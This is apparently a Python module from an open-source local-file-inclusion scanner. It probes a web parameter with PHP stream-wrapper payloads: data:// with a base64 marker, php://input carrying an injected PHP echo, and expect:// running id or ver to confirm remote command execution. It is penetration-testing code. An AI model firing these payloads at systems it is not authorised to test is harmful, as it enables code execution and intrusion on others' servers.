# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

from base64 import b64encode
from lib.techniques.base import BaseTechnique, Finding
from lib.logger import random_string


class WrapperTechnique(BaseTechnique):
    """Detect various PHP stream wrappers beyond php://filter.

    Tested wrappers:
    - ``data://``          — inline data inclusion (allow_url_include required)
    - ``php://input``      — include POST body as file content
    - ``expect://``        — command execution via expect wrapper
    - ``php://fd/0-2``     — file descriptor access
    """

    technique_id = 'WRAP'
    technique_name = 'PHP wrapper detection'

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'

        # Try each wrapper; return the first that succeeds
        tests = [
            self._test_data_wrapper,
            self._test_php_input,
            self._test_expect,
        ]

        for test_fn in tests:
            result = test_fn(parts, injection_index, http_method, param_name)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                return result

        return None

    # ------------------------------------------------------------------
    # data:// wrapper
    # ------------------------------------------------------------------
    def _test_data_wrapper(self, parts, idx, http_method, param_name):
        marker = random_string()
        encoded = b64encode(marker.encode()).decode()
        payload = f'data://text/plain;base64,{encoded}'

        msg = f"testing 'data://' wrapper inclusion"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        resp, _ = self._inject_payload(payload, idx, parts, http_method)
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        self._check_response(resp)

        if marker in resp.body:
            self.logger.info(
                f"{http_method} parameter '{param_name}' supports "
                f"'data://' wrapper inclusion (allow_url_include is ON).",
                bold=True)
            self._set_php(self.config)
            return Finding(
                http_method=http_method,
                param_name=param_name,
                technique_type='data:// wrapper',
                payload=payload,
                move=0,
            )
        return None

    # ------------------------------------------------------------------
    # php://input
    # ------------------------------------------------------------------
    def _test_php_input(self, parts, idx, http_method, param_name):
        msg = "testing 'php://input' wrapper"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        php_marker = random_string()
        text_marker = random_string()
        payload = 'php://input'
        post_body = f'{text_marker}<?php echo "{php_marker}"; ?>'

        resp, _ = self._inject_payload_with_body(
            payload, idx, parts, http_method, post_body=post_body)
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        self._check_response(resp)

        body = resp.body
        php_tag = f'<?php echo "{php_marker}"; ?>'

        if php_marker in body and php_tag not in body:
            self.logger.info(
                f"{http_method} parameter '{param_name}' supports "
                f"'php://input' wrapper — PHP code was executed "
                f"(allow_url_include is ON).", bold=True)
            self._set_php(self.config)
            return Finding(
                http_method=http_method,
                param_name=param_name,
                technique_type='php://input wrapper (code exec)',
                payload=payload,
                move=0,
            )

        if text_marker in body:
            self.logger.info(
                f"{http_method} parameter '{param_name}' supports "
                f"'php://input' wrapper — POST body was included but "
                f"not executed as PHP code.", bold=True)
            return Finding(
                http_method=http_method,
                param_name=param_name,
                technique_type='php://input wrapper',
                payload=payload,
                move=0,
            )

        return None

    # ------------------------------------------------------------------
    # expect://
    # ------------------------------------------------------------------
    def _test_expect(self, parts, idx, http_method, param_name):
        os_type = self.config.os_type

        # Linux: expect://id → uid=...gid=...
        if os_type in ('linux', 'all'):
            result = self._test_expect_cmd(
                parts, idx, http_method, param_name,
                cmd='id', fingerprints=['uid=', 'gid='])
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                return result

        # Windows: expect://ver → "Microsoft Windows ["
        if os_type in ('windows', 'all'):
            result = self._test_expect_cmd(
                parts, idx, http_method, param_name,
                cmd='ver', fingerprints=['Microsoft Windows ['])
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                return result

        return None

    def _test_expect_cmd(self, parts, idx, http_method, param_name,
                         cmd, fingerprints):
        payload = f'expect://{cmd}'
        msg = f"testing 'expect://{cmd}' wrapper"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        resp, _ = self._inject_payload(payload, idx, parts, http_method)
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        self._check_response(resp)

        if all(fp in resp.body for fp in fingerprints):
            self.logger.info(
                f"{http_method} parameter '{param_name}' supports "
                f"'expect://' wrapper (cmd: {cmd}) — remote command "
                f"execution is possible!", bold=True)
            self._set_php(self.config)
            return Finding(
                http_method=http_method,
                param_name=param_name,
                technique_type='expect:// wrapper',
                payload=payload,
                move=0,
            )
        return None

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------
    def _inject_payload_with_body(self, payload_str, injection_index,
                                   parts, http_method, post_body=''):
        """Like _inject_payload but overrides the POST body for php://input."""
        from lib.tamper import apply_tampers
        from lib.techniques.base import combine_injection

        full_payload = self.config.prefix + payload_str + self.config.suffix
        full_payload = apply_tampers(self.config.tamper_names, full_payload)
        test_case = combine_injection(full_payload, injection_index, parts)
        self.logger.payload(test_case)

        if http_method == 'GET':
            return self.client.send_request(
                url_override=test_case, post_override=post_body), test_case
        else:
            return self.client.send_request(post_override=test_case), test_case

    @staticmethod
    def _set_php(cfg):
        if cfg.backend_app == 'all':
            cfg.backend_app = 'php'
